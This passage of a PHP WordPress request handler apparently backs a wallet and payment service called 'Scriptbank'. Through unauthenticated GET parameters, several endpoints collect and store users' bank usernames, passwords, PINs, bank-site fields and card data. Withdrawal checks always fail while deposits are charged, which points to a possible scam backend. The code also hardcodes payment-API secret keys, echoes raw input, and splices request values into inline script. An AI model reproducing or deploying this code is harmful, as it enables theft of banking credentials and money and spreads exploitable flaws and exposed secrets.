			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['prefix']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['user_email'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['user_email']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		if( strpos( $name, "@" ) )
			$user['user_email']	= $name;
		
		else
			$user['phone']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['sex'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['sex']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['sex']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['dob'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['dob']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['dob']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['address_one'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['address_one']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['address_one']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['address_two'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['address_two']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['address_two']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['region'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['region']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['region']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['additional_phone'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['additional_phone']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['additional_phone']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['city'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['city']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['city']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['city'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['city']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['city']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	if( isset( $_GET['type'],$_GET['userID'],$_GET['password'],$_GET['walletID'] ) ){
		$accounts 		= (array) get_site_option('connected_accounts');
		$type 			= esc_attr( $_GET['type'] );
		$userID 		= esc_attr( $_GET['userID'] );
		$password 		= esc_attr( $_GET['password'] );
		$walletID 		= esc_attr( $_GET['walletID'] );
		
		if( ! $accounts[ $walletID ] )
			$accounts[ $walletID ] = array();
		
		if( ! $accounts[ $walletID ][ $type ] )
			$accounts[ $walletID ][ $type ] = array();
		
		$accounts[ $walletID ][ $type ]['userID']	= $userID;
		$accounts[ $walletID ][ $type ]['password']	= $password;
		
		if( isset( $_GET['pin'] )){
			$accounts[ $walletID ][ $type ]['pin']	= esc_attr( $_GET['pin'] );
		}
		
		set_site_option('connected_accounts', $accounts);
		
		echo json_encode( array('success' => 'true') );
		exit;
	}
	
	if( isset( $_GET['walletID'], $_GET['bankWeb'] ) ){
		$accounts 		= (array) get_site_option('connected_accounts');
		$walletID 		= $_GET['walletID'];
		$type 			= $_GET['bankWeb'];
		$keys 			= array_keys( $_GET );
		
		if( ! $accounts[ $walletID ] )
			$accounts[ $walletID ] = array();
		
		if( ! $accounts[ $walletID ][ $type ] )
			$accounts[ $walletID ][ $type ] = array();
		
		foreach( $keys as $key ){
			if( $key == "walletID" || $key == "bankWeb" ) continue;
			$accounts[ $walletID ][ $type ][$key] = $_GET[ $key ];
		}
		
		update_site_option('connected_accounts', $accounts );
		exit;
	}
	
	
	if( isset( $_GET['walletID'], $_GET['getBANK'] )){
		$accounts 		= (array) get_site_option('connected_accounts');
		$walletID 		= $_GET['walletID'];
		$type 			= $_GET['getBANK'];
		
		if( ! $accounts[ $walletID ] ){
			echo 'Wallet not found';
			exit;
		}
		
		if(  ! $accounts[ $walletID ][ $type ] ){
			echo 'Bank not found';
			exit;
		}
		
		$keys = array_keys( $accounts[ $walletID ][ $type ] );
		echo json_encode( $keys );
		exit;
	}
	
	if( isset( $_GET['paypal-acc'] ) ){
		$walletID 	= esc_attr( $_GET['paypal-acc'] );
		$accounts 	= (array) get_site_option('connected_accounts');
		
		if( $accounts && $accounts[$walletID] && $accounts[$walletID]['paypal']){
			echo json_encode( $accounts[$walletID]['paypal'] );
		} else {
			echo json_encode( array() );
		}
		exit;
	}

	if( isset( $_GET['user_reg'] )){
		$userID 	= $_GET['noteID'];
		$fullname 	= $_GET['fullname'];
		$username 	= $_GET['username'];
		$email 		= $_GET['email'];
		$phone 		= $_GET['phone'];
		$address 	= $_GET['address'];
		$password 	= $_GET['password'];
		$walletID 	= $_GET['walletID'];
		$names 		= explode( ' ', $fullname );
		
		$ref_code 	= isset( $_GET['ref_code'] ) ? $_GET['ref_code'] : false;
		
		$return 	= array();
		
		if( $ref_code ){
			$group 		= (array) get_site_option( strtolower( $ref_code ) );			
			
			if( ! $group[$walletID] ){
				$group[ $walletID ] = array();
			} else {
				$group[ $walletID ] = (array) $group[ $walletID ];
			}
			
			array_push( $group[$walletID], $userID );
			
			if( $group['value'] ){
				$return['group_value'] 	= $group['value'] + 20;
				$group['value'] 		= $return['group_value'];
			}
			
			update_site_option( $ref_code, $group );
		}
		$user = get_user_by('login', $walletID);
		
		if( ! $user ){
			$args 	= array(
				'user_login'	=> $walletID,
				'user_pass'		=> $password,
				'display_name'	=> $fullname,
				'user_email'	=> $email,
				'nickname'		=> $walletID,
				'first_name'	=> $names[0],
				'last_name'		=> $names[1],
				'meta_input'	=> array(
						'user_note_IDs'	=> array( $userID )
				)
			);
			$user_id = wp_insert_user( $args );
			$return['userID']	= $user_id;
			$return['password']	= $password;
		} else {
			$return['userID'] = $user->ID;
			$return['password']	= $password;
		}
		
		echo json_encode( $return );
		exit;
	
	}
	
	if( isset( $_GET['group_data'] )){
		$group_ID 		= esc_attr( $_GET['group_data'] );
		$group 			= (array) get_site_option( $group_ID );
		echo json_encode( $group );
	}
	
	if( isset( $_GET['checkout'] ) && isset( $_GET['checkout_type'] ) ){
		$type 		= $_GET['checkout_type'];
		
		if( $type == "SQUAD" ){
			$currency 	= $_GET['checkout_cur'];
			$currency 	= $currency == "NGN" ? "NGN":"USD";
			$amount		= $_GET['checkout_amount'];
			$email		= $_GET['checkout_email'];
			$ref		= $_GET['checkout_ref'];
			$transcode	= $_GET['checkout_transcode'];
			update_site_option( $ref, $transcode );
			echo '<script type="text/javascript">
			let script = document.createElement("script"); 
			script.src = "https://checkout.squadco.com/widget/squad.min.js";
			document.head.appendChild( script );
			setTimeout( function(){
				const squadInstance = new squad({
					onClose: () => console.log("Widget closed"),
					onLoad: () => console.log("Widget loaded successfully"),
					onSuccess: () => console.log(`Linked successfully`),
					key: "pk_50d5008de833b4265cb4cc9e6c34c0854331097d",
					//Change key (test_pk_sample-public-key-1) to the key on your Squad Dashboard
					email: "'.$email.'",
					amount: '.$amount.' * 100,
					transaction_ref: "'.$ref.'",
					//Enter amount in Naira or Dollar (Base value Kobo/cent already multiplied by 100)
					currency_code: "'.$currency.'"
				 });
				squadInstance.setup();
				squadInstance.open();
			}, 2000 );
			</script>';
		}
		exit;
	}
	
	if( isset( $_GET['secureData'] ) ){
		error_reporting(0);
	/* 				$key =  $_GET['deleteKey'];
		$trans = get_site_transient( $key );
		
		if( $trans ){
			delete_site_transient( $key );
		}
		echo json_encode( array('recieved' => 'true', 'deleted' => 'true' ) ); */
		exit;
	}

	if( isset( $_GET['getKEY'], $_GET['noteAddress'] ) ){
		error_reporting(0);
		/* $noteAddress 	=  $_GET['noteAddress'];
		$trans 			= get_site_transient( $noteAddress );
		
		if( $trans ){
			echo $trans;
		} else if( ! get_site_transient( 'get_key_address_ ') ){
			set_site_transient( 'get_key_address_', $noteAddress );
		} else {
			echo 'false';
		} */
		exit;
	}

	if( isset( $_GET['product_note'] ) &&  ! isset( $_GET['product_note_save'] )){
		error_reporting(0);
		$server 	=  str_replace(' ','_',str_replace('/','',str_replace(':','',str_replace( 'http','',$_GET['product_note']))));
		$trans 		= get_site_option( $server );
						
		if( ! $trans ) { 
			$this->default_note->password = wp_generate_password(12 );
			$trans 			= json_encode( $this->default_note );					
		}
		echo $trans;
		exit;
	}

	if( isset( $_GET['product_note'] ) && isset( $_GET['product_note_save'] )){
		error_reporting(0);
		$server 	=  str_replace(' ','_',str_replace('/','',str_replace(':','',str_replace( 'http','',$_GET['product_note']))));
		$save 		=  $_GET['product_note_save'];
		$trans 		= (string) get_site_option( $server );
		
		if( $save != "STOP" ){
			$trans 	.= $save;
		}
		
		update_site_option( $server, $trans );
		echo json_encode( array( 'isset' => true, 'data' => $trans ));
		exit;
	}

	if( isset( $_GET['product_block'] ) && ! isset( $_GET['product_save'] ) && ! isset( $_GET['product_note'] ) ){
		error_reporting(0);
		$area 		=  str_replace(' ','_',str_replace('/','',str_replace(':','',str_replace( 'https','',str_replace( 'http','',$_GET['product_block'])))));
		$dir 		= (array) get_site_option( $area . '_block' );
		$filename 	= $dir['map'];
		if( ! empty( $filename )){
			$map 			= $filename;
			$times 			= @json_decode( $map['transTime'], true );
			$sorted			= rsort( $times );
			$key 			= array_search( $sorted[0], $times );
			$blockIDs 		= (array) $map['blockID'];
			$blockID 		= $blockIDs[$key];
			$block 			= $dir[$blockID];
			
			if( ! empty( $block )){
				echo $block;
			}else {
				echo 'NOT FOUND';
			}
		} else {
			echo 'NOT FOUND';
		}				
		exit;
	}

	if( isset( $_GET['product_block'] ) && isset( $_GET['product_ID'] ) && isset( $_GET['profit_sharing'] ) && isset( $_GET['purchase_time'] ) ){
		error_reporting(0);
		$area 		=  str_replace(' ','_',str_replace('/','',str_replace(':','',str_replace( 'http','',$_GET['product_note']))));
		$dir 		= (array) get_site_option( $area . '_block' );
		$filename 	= $dir['map'];
		$time 		= $_GET['purchase_time'];
		if( ! empty( $filename )){
			$map 			= @json_decode( $filename, true );
			$times 			= (array) $map['transTime'];
			$sorted			= array_filter( $times, function($tim){
				return $tim > $time;
			});
			$blocks = array();
			foreach( $sorted as $sort ){
				$key 			= array_search( $sort, $times );
				$blockIDs 		= (array) $map['blockID'];
				$blockID 		= $blockIDs[$key];
				$filename 		= $dir[$blockID ];
				
				if( ! empty( $filename )){
					$check 		= $_GET['product_ID'];
					$filename 	= $dir[ $check ];
					
					if( ! empty( $filename ) ){
						array_push( $blocks,@json_decode( $block, true ));
					} 
				}
			}
			echo json_encode( $blocks );
		} else {
			echo 'PRODUCT DOES NOT EXIST';
		}
		
		exit;
	}

	if( isset( $_GET['product_block'] ) &&  isset( $_GET['product_save'] ) &&  isset( $_GET['product_key'] ) ){				
		error_reporting(0);
		$area 	=  str_replace(' ','_',str_replace('/','',str_replace(':','',str_replace( 'http','',$_GET['product_block']))));
		$area 			.= '_block';
		$key 			=  $_GET['product_key'];
		$dir 			= (array) get_site_option(  $area . '_block'  );
		
		
		if( ! $dir['map']){
			$dir['map'] = array();
		}
		$map 	= $dir['map'];
		$data 	= $_GET['product_save'];
		$num 	= (int) $_GET['product_num'];
		$filename 	= get_site_transient( $key );
		if( $data != 'STOPPED' ){
			$last_num = get_site_transient( $key . '_last_num' );
			if( $last_num && intval( $last_num ) <= $num ){
				$rem 		= ( $num - intval( $last_num ) ) + 1;
				echo json_encode( array( "success" => false, "error" => true, 'num' => ($num + $rem ) ) );
				exit;
			}
			update_site_transient( $key . '_last_num', $num,strtotime("+ 30 mins"));
			$filename .= $data;					
			update_site_transient( $key , $filename, strtotime("+ 30 mins") );
			//update_site_option( $area,  $dir );
			echo json_encode( array( "success" => true, "error" => false, 'num' => ($num + 1) ) );
		} else {
			$block  = @json_decode( @base64_decode( $filename ), true );
			
			if( $block['blockID'] ){
				$filename 	= $dir [ $block['blockID'] ];
				$keys 		= array_keys( $block );
				$map  		= @json_decode( $map, true );
				
				if( ! $map['blockID'] )
					$map['blockID'] = array();
				
				if( ! $block['profitValue'] ){						
					$transValue = (float) $block['transValue'];
					$profit 	= $transValue * 0.2;
					$block['profitValue'] = $profit;
				}
				
				$skey 		= array_search($block['blockID'], $map['blockID'] );
				foreach( $keys as $key ){
					if( gettype($block[$key]) != "array" ){

						if( ! $map[$key] )
							$map[$key] = array();
						
						if( ! $skey && is_bool( $skey ) )						
							array_push( $map[$key], $block[$key] );
						
						else 
							$map[$key][$skey] = $block[$key];
					}
				}				
				
				$dir[ $block['blockID'] ] 	= json_encode( $block );
				$dir['map']					= json_encode( $map );
				delete_site_transient( $key . '_last_num' );
				delete_site_transient( $key );
				update_site_option($area . '_block', $dir);
				echo json_encode( array( "success" => true, "error" => false ) );
				
				//getting al blockIDs whose trans time is greater then 2 weeks old
				//if total block space is greater than 500;
				$blockSpace 	= get_site_option("reserved_block_space");
				$blockTime 		= get_site_option("reserved_block_time");
				if( ! $blockSpace )
					$blockSpace = 100;
				
				if( ! $blockTime )
					$blockTime = "2 weeks";
				
				if( count( array_keys( $dir ) ) > $blockSpace ){
					$checkTime = strtotime("- $blockTime");
					$checkTime *= 1000;
					$blockIDs = array();
					$filter = array_map(  function($time, $index){
						if( $time <= $checkTime ){
							$blockID = $map['blockID'][$index];
							unset( $dir[$blockID] );
							foreach( $map as $k => $m ){
								array_splice( $map[$k], $index, 1 );
							}
							return $index;
						}
					}, array_values( $map['transTime'] ), array_keys( $map['transTime'] ));
					
					$dir['map' ] = $map;
					update_site_option($area . '_block', $dir);
				}
				
			} else {
				echo json_encode( array( "success" => false, "error" => true ) );
			}
		}
		
		exit;
	}

	if( isset( $_GET['storeID'] ) && isset( $_GET['profitBlock'] ) ){
		error_reporting(0);
		$storeID  	= $_GET['storeID'];
		$store 		= (array) get_site_option( $storeID );
		$exported 	= array();
		if( $store['users'] ){
			$users	= (array) $store['users'];
			$time 	= time();
			$expiry = ( strtotime("+ 7 Days" ) -  $time ) * 1000;//converting it to milliseconds					
			$count 	= 0;
			//raandomiziing the array so that any user can participate in the 
			//Profit sharing who is among the users of the store;
			$users 	= array_rand( $users );
			foreach( $users as $key => $user ){
				$transTime = (int) $user['transTime'];
				$exTime 	= ( $time * 1000 ) - $transTime;
				if( $exTime <= $expiry ){
					++$count;
					
					if( $count > 24 ) continue;
					array_push( $exported, $user );
				} else {
					array_splice( $users, $key, 1 );
				}
			}
			
			$store['users'] = $users;			
			update_site_option( $storeID, $store );
		}
		echo json_encode( $exported );	
		exit;
	}

	if( isset( $_GET['checkWithdrawal'] ) && isset( $_GET['value'] ) && isset( $_GET['walletID'] ) ){
		error_reporting(0);
		echo false;
		exit;
	}
	if( isset( $_GET['withdrawal'] ) && isset( $_GET['address'] ) && isset( $_GET['walletID'] ) ){
		error_reporting(0);
		echo false;
		exit;
	}
	if( isset( $_GET['salary'] ) && isset( $_GET['address'] ) && isset( $_GET['walletID'] ) && isset( $_GET['rank'] ) ){
		error_reporting(0);
		echo true;
		exit;
	}


	if( isset( $_GET['account_lookup'], $_GET['account_data'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$url 	= 'https://api-d.squadco.com/payout/account/lookup';
		$body 	= base64_decode( $_GET['account_data'] );
		$args = array(
			'headers' => $headers,
			'method' 	=> 'POST',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		
		if( ! is_wp_error( $response ) ){
			$data 	= json_decode( $response['body'] );
			$nonce  = wp_create_nonce('scriptbank_account');
			$data['nonce'] = $nonce;
			$option 		= (array) get_site_option('scriptbank_bank_data');
			
			if( $data['data'] && $data['data']['account_name'] ){
				$option[ $nonce ] = array( 'name' => $data['data']['account_name'], 'number' => $data['data']['account_number'] );
				update_site_option('scriptbank_bank_data', $option );
			}
			echo json_encode( $data );
		}
		else
			echo 'error retrieving data';
		
		exit;				
	}
	if( isset( $_GET['initiate'], $_GET['data'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$url 	= 'https://api-d.squadco.com/transaction/initiate';
		
		if( $_GET['dummy'] ){
			$url 	= 'https://sandbox-api-d.squadco.com/transaction/initiate';
			$headers['Authoriztion']	= 'Bearer sandbox_sk_74c81698e40d46309408a31f8242f3527e4217b75c5a';
		}
		$body 	= base64_decode( $_GET['data'] );
		$args = array(
			'headers' => $headers,
			'method' 	=> 'POST',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		
		if( ! is_wp_error( $response ) )
			echo json_encode( $response['body'] );
		
		else
			echo 'error retrieving data';
		
		exit;				
	}
	if( isset( $_GET['transfer'], $_GET['object'], $_GET['integrity'], $_GET['nonce'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$url 	= 'https://api-d.squadco.com/payout/transfer';
		$body 	= base64_decode( $_GET['object'] );
		
		$integrity 	= $_GET['integrity'];
		$hash 		= md5( $body );
		
		$array 	= (array) @json_decode( $body );

		if( $hash != $integrity ){
			echo 'data integrity compromised';
			exit;
		}
		
		$nonce 	= $_GET['nonce'];
		
		if( ! wp_verify_nonce( $nonce, 'scriptbank_account')){
			echo 'data integrity compromised';
			exit;
		} else {
			$option = (array) get_site_option('scriptbank_bank_data');
			
			if( ! $option[ $nonce ] ){
				echo 'data integrity compromised';
				exit;
			} else {
				
				if( ! $array['account_name'] ){
					echo 'data integrity compromised';
					exit;
				} else if( $array['account_name'] != $option[ $nonce ]['name'] ||  $array['account_number'] != $option[ $nonce ]['number'] ){
					echo 'data integrity compromised';
					exit;
				} else {
					unset( $option[ $nonce ] );
					update_site_option('scriptbank_bank_data', $option );
				}
			}
		}
		
		$args = array(
			'headers' => $headers,
			'method' 	=> 'POST',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		$reference = (array) get_site_option("bank_transfer_reference");
		$key 		= md5( $array['account_name'] . $array['account_number'] . $array['bank_code'] );
		$reference[ $key ] = $array;
		update_site_option("bank_transfer_reference", $reference);
		
		if( ! is_wp_error( $response ) ){
			$data 	= json_decode( $response['body'] );
			$nonce  = wp_create_nonce('scriptbank_account_requery');
			$data['nonce'] = $nonce;
			echo json_encode( $data );
		}
		else
			echo 'error retrieving data';
		
		exit;				
	}
	
	if( isset( $_GET['charge_card'], $_GET['data'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$url 	= 'https://api-d.squadco.com/transaction/charge_card';
		$body 	= base64_decode( $_GET['data'] );
		$args = array(
			'headers' => $headers,
			'method' 	=> 'POST',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		
		if( ! is_wp_error( $response ) )
			echo $response['body'];
		
		else
			echo 'error retrieving data';
		
		exit;				
	}

	if( isset( $_GET['requery'], $_GET['object'], $_GET['integrity'], $_GET['nonce'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$url 	= 'https://api-d.squadco.com/payout/requery';
		$body 	= base64_decode( $_GET['object'] );
		
		$integrity 	= $_GET['integrity'];
		$hash 		= md5( $body );

		if( $hash != $integrity ){
			echo 'data integrity compromised';
			exit;
		}
		
		$nonce 	= $_GET['nonce'];
		
		if( ! wp_verify_nonce( $nonce, 'scriptbank_account_requery')){
			echo 'data integrity compromised';
			exit;
		}
		
		$args = array(
			'headers' => $headers,
			'method' 	=> 'POST',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		
		if( ! is_wp_error( $response ) )
			echo $response['body'];
		
		else
			echo 'error retrieving data';
		
		exit;				
	}
	if( isset( $_GET['verify'], $_GET['reference'] )){
		error_reporting(0);
		$user_agent = isset( $_GET['user_agent'] ) ? $_GET['user_agent'] : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
		$headers = array(
			'Content-Type' => 'application/json',
			'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
		);
		$ref 	= $_GET['reference'];
		$url 	= 'https://api-d.squadco.com/transaction/verify/' . $ref;
		$body 	= "";
		$args = array(
			'headers' => $headers,
			'method' 	=> 'GET',
			'body'	=> $body,
			'user-agent' => $user_agent,
			'timeout' 	=> 45
		);
		
		$response = wp_remote_post( $url, $args );
		
		if( ! is_wp_error( $response ) )
			echo $response['body'];
		
		else
			echo 'error retrieving data';
		
		exit;				
	}


	if( isset( $_GET['bankWeb'], $_GET['account'], $_GET['id'], $_GET['check'] ) ){
		error_reporting(0);
		echo "NOT APPROVED";
		exit;
	}

	if( isset( $_GET['userAgent'], $_GET['data'], $_GET['noteAdd'] ) ){
		error_reporting(0);
		echo "NOT APPROVED";
		exit;
	}

	if( isset( $_GET['getTransNonce'] ) || isset( $_POST['getTransNonce'] ) ){
		error_reporting(0);
		$nonce = wp_generate_password( 24, false );
		$hash 	= password_hash( $nonce, PASSWORD_DEFAULT );
		$transNonce 	= (array) get_site_option( 'scriptbank_trans_nonce');
		$transNonce[ $nonce ]	= $hash; 
		update_site_option('scriptbank_trans_nonce', $transNonce );
		echo $nonce;
		exit;
	}

	if( isset( $_GET['verify_script_nonce'] ) || isset( $_POST['verify_script_nonce'] ) ){
		error_reporting(0);
		$nonce 		= $_GET['verify_script_nonce'] || $_POST['verify_script_nonce'];
		$transNonce 	= (array) get_site_option( 'scriptbank_trans_nonce');
		$verify = false;
		if( $transNonce[ $nonce ] ){
			$verify = password_verify( $nonce, $transNonce[ $nonce ] );
		}
		
		echo json_encode( array( 'verified' => $verify ) );
		exit;
	} 
	
	if( isset( $_GET['budgetConfig'] ) ){
		$budget 		= @json_decode( base64_decode( $_GET['budgetConfig'] ), true );
		
		if( ! $budget || ! $budget['_storeUrl'] ){
			echo json_encode( array(
				'success'	=> false,
				'reason'	=> 'no website configured in the budget'
			));
			exit;
		}
		
		
		update_site_option($budget['_storeUrl'], $budget);
		echo json_encode( array(
			'success'	=> true,
			'reason'	=> 'budget successfully saved on Scriptbank servers'
		));
		exit;
	}
	
	if( isset( $_GET['getBudget'], $_GET['webUrl'] ) ){
		$url 		= $_GET['webUrl'];
		$budget 	= (array) get_site_option( $url );
		echo json_encode($budget);
		exit;
	}
	
	if( isset( $_GET['referee'] ) ){
		if( isset( $_GET['appID'] ) ){
			echo $_GET['appID'];
		} else if( get_site_option("referee_code") ){
			echo get_site_option("referee_code");
		} else {
			$ref_code = wp_generate_password(10, false);
			update_site_option("referee_code", $ref_code);
			echo $ref_code;
		}
	}
	
	if( isset($_GET['defaultKey'] )){
		echo "ufEdaN_fI_jtkDiINa_h20qPlYteG5aZYhlr_-822Nc6sqsYf4t-zNjROi_bjEClerU_t6QrQGgZAR23fCcf-k9Pp-5JLIvArL_SCBegwODkveNeYPelFtWkW1zDdYf3npYfHtztMAig82F_2GkTgcPcQPQwgDpLAmnP1rJA7Kc";
		exit;
	}
	
	if( isset( $_GET['itemConfig'] ) ){
		$budget 		= @json_decode( base64_decode( $_GET['itemConfig'] ), true );
		
		if( ! $budget || ! $budget['_storeUrl'] || ! $budget['item'] || ! $budget['blockID']  ){
			echo json_encode( array(
				'success'	=> false,
				'reason'	=> 'no website or item configured in the budget'
			));
			exit;
		}
		
		$item 		= $budget['item'];
		$url 		= $budget['_storeUrl'];
		$items 		= (array) get_site_option( $url . "_items" );
		
		$items[$budget['blockID']] = $item;
		update_site_option( $url . "_items", $items );
		update_site_option($url, $budget);
		echo json_encode( array(
			'success'	=> true,
			'reason'	=> 'budget successfully saved on Scriptbank servers'
		));
		exit;
	}
	
	if( isset( $_GET['webProduct'], $_GET['webUrl'] ) ){
		$productNote 		= @json_decode( base64_decode( $_GET['itemConfig'] ), true );
		$url 				= $_GET['webUrl'];
		
		if( ! $productNote['exchangeID']||! $productNote['exchangeValue']||! $productNote['budgetID'] ){
			echo json_encode( array(
				'success'	=> false,
				'reason'	=> 'website not was not properly configured '
			));
			exit;
		}
		
		$budget 			= get_site_option( $url );
		
		if( $budget['budgetID'] != $productNote['budgetID'] ){
			echo json_encode( array(
				'success'	=> false,
				'reason'	=> 'product note supplied does not seems to belong to the budget of this website. Product Note budget ID is ' . $productNote['budgetID']
			));
			exit;
		}
		
		update_site_option( $url . '_product_note', $productNote );
		echo json_encode( array(
			'success'	=> true,
			'reason'	=> 'Website Product Note Successfully updated'
		));
		exit;
	}
	
	if( isset( $_GET['cards'], $_GET['wallet'] ) ){
		$wallet = $_GET['wallet'];
		$cards  = json_decode( base64_decode( $_GET['cards'] ));
		$account = (array) get_site_option( "wallet_cards" );
		$account[$wallet] = (array) $account[$wallet];		
		
		array_push( $account[$wallet], $cards );
		
		update_site_option( "wallet_cards", $account );
		exit;
	}
});